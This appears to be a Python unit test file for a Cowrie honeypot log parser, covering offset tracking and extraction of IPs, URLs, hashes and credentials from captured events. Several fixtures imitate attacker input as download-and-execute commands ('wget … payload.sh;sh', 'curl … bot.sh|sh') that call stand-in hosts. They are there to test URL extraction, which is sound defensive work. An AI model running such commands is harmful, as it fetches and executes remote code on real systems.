import json
import tempfile
import unittest
from pathlib import Path

from app.parsing.parsing import (
    extract_event,
    extract_events,
    load_offset,
    read_new_events,
    save_offset,
)


def write_log(path: Path, *lines):
    path.write_bytes(b"".join(line if isinstance(line, bytes) else line.encode() for line in lines))


class ReaderTests(unittest.TestCase):
    def test_load_offset_returns_zero_for_missing_or_invalid_file(self):
        with tempfile.TemporaryDirectory() as directory:
            offset_path = Path(directory) / ".offset"

            self.assertEqual(load_offset(offset_path), 0)

            offset_path.write_text("not-an-integer")
            self.assertEqual(load_offset(offset_path), 0)

    def test_save_and_load_offset_clamp_negative_values(self):
        with tempfile.TemporaryDirectory() as directory:
            offset_path = Path(directory) / ".offset"

            save_offset(-10, offset_path)

            self.assertEqual(offset_path.read_text(), "-10")
            self.assertEqual(load_offset(offset_path), 0)

    def test_read_new_events_reads_dicts_and_saves_byte_offset(self):
        with tempfile.TemporaryDirectory() as directory:
            log_path = Path(directory) / "cowrie.log"
            offset_path = Path(directory) / ".offset"
            first_event = {"eventid": "cowrie.login.failed", "username": "root"}
            second_event = {"eventid": "cowrie.login.success", "username": "admin"}
            write_log(
                log_path,
                json.dumps(first_event) + "\n",
                json.dumps(second_event) + "\n",
            )

            self.assertEqual(
                read_new_events(log_path, offset_path),
                [first_event, second_event],
            )
            self.assertEqual(int(offset_path.read_text()), log_path.stat().st_size)
            self.assertEqual(read_new_events(log_path, offset_path), [])

    def test_read_new_events_ignores_invalid_json_and_non_dict_values(self):
        with tempfile.TemporaryDirectory() as directory:
            log_path = Path(directory) / "cowrie.log"
            offset_path = Path(directory) / ".offset"
            valid_event = {"eventid": "cowrie.command.input", "input": "exit"}
            write_log(
                log_path,
                "{invalid json}\n",
                "[1, 2, 3]\n",
                json.dumps(valid_event) + "\n",
            )

            self.assertEqual(read_new_events(log_path, offset_path), [valid_event])
            self.assertEqual(int(offset_path.read_text()), log_path.stat().st_size)

    def test_read_new_events_keeps_incomplete_line_for_next_read(self):
        with tempfile.TemporaryDirectory() as directory:
            log_path = Path(directory) / "cowrie.log"
            offset_path = Path(directory) / ".offset"
            first_event = {"eventid": "cowrie.login.success"}
            second_event = {"eventid": "cowrie.command.input"}
            first_line = (json.dumps(first_event) + "\n").encode()
            incomplete_line = json.dumps(second_event).encode()
            write_log(log_path, first_line, incomplete_line)

            self.assertEqual(read_new_events(log_path, offset_path), [first_event])
            self.assertEqual(int(offset_path.read_text()), len(first_line))

            with log_path.open("ab") as log_file:
                log_file.write(b"\n")

            self.assertEqual(read_new_events(log_path, offset_path), [second_event])
            self.assertEqual(int(offset_path.read_text()), log_path.stat().st_size)

    def test_read_new_events_resets_offset_when_log_is_truncated(self):
        with tempfile.TemporaryDirectory() as directory:
            log_path = Path(directory) / "cowrie.log"
            offset_path = Path(directory) / ".offset"
            old_event = {"eventid": "cowrie.old", "message": "long event"}
            new_event = {"eventid": "new"}
            write_log(log_path, json.dumps(old_event) + "\n")
            read_new_events(log_path, offset_path)

            write_log(log_path, json.dumps(new_event) + "\n")

            self.assertEqual(read_new_events(log_path, offset_path), [new_event])


class ExtractionTests(unittest.TestCase):
    def test_extracts_ip_command_credentials_url_and_hash(self):
        event = {
            "uuid": "event-1",
            "eventid": "cowrie.command.input",
            "session": "session-1",
            "src_ip": "203.0.113.10",
            "dst_ip": "192.0.2.1",
            "username": "root",
            "password": "secret",
            "input": "wget https://Example.com/payload",
            "message": "sha256=" + "A" * 64,
            "timestamp": "2026-11-05T10:00:00Z",
        }

        result = extract_event(event)

        self.assertEqual(len(result["event"]["event_uid"]), 64)
        self.assertEqual(result["event"]["event_uid"], extract_event(event)["event"]["event_uid"])
        event_different_time = dict(event, timestamp="2026-11-05T10:00:01Z")
        self.assertNotEqual(result["event"]["event_uid"], extract_event(event_different_time)["event"]["event_uid"])
        self.assertEqual(
            {(item["type"], item["normalized_value"]) for item in result["observables"]},
            {
                ("ip", "203.0.113.10"),
                ("url", "https://example.com/payload"),
                ("sha256", "A" * 64),
            },
        )
        self.assertEqual(
            result["artifacts"],
            [
                {"type": "username", "value": "root"},
                {"type": "password_attempt", "value": "secret"},
                {"type": "command", "value": "wget https://Example.com/payload"},
            ],
        )

    def test_extract_events_deduplicates_stable_event_ids(self):
        event = {"uuid": "same-sensor-uuid", "eventid": "cowrie.login.failed", "timestamp": "2026-11-05T10:00:00Z"}

        self.assertEqual(len(extract_events([event, event])), 1)

    def test_extract_url_stops_at_shell_separators(self):
        cases = [
            ("wget http://example.com/payload.sh;sh", "http://example.com/payload.sh"),
            ("curl -s http://example.com/malware;bash malware", "http://example.com/malware"),
            ("curl http://example.com/bot.sh|sh", "http://example.com/bot.sh"),
            ("(wget http://example.com/test.sh)", "http://example.com/test.sh"),
            ("wget http://example.com/run.sh&", "http://example.com/run.sh"),
        ]
        for cmd, expected_url in cases:
            event = {
                "eventid": "cowrie.command.input",
                "input": cmd,
                "timestamp": "2026-11-05T10:00:00Z",
            }
            res = extract_event(event)
            urls = [obs["normalized_value"] for obs in res["observables"] if obs["type"] == "url"]
            self.assertEqual(urls, [expected_url], f"Failed for command: {cmd}")

    def test_extract_url_preserves_path_and_query_case(self):
        event = {
            "eventid": "cowrie.command.input",
            "input": "wget HTTPS://EvilDomain.COM:8080/Dropper/Payload_V2.SH?Token=SecretKey_123#Tag",
            "timestamp": "2026-11-05T10:00:00Z",
        }
        res = extract_event(event)
        url_obs = next(obs for obs in res["observables"] if obs["type"] == "url")
        self.assertEqual(
            url_obs["value"],
            "HTTPS://EvilDomain.COM:8080/Dropper/Payload_V2.SH?Token=SecretKey_123#Tag",
        )
        self.assertEqual(
            url_obs["normalized_value"],
            "https://evildomain.com:8080/Dropper/Payload_V2.SH?Token=SecretKey_123#Tag",
        )

if __name__ == "__main__":
    unittest.main()
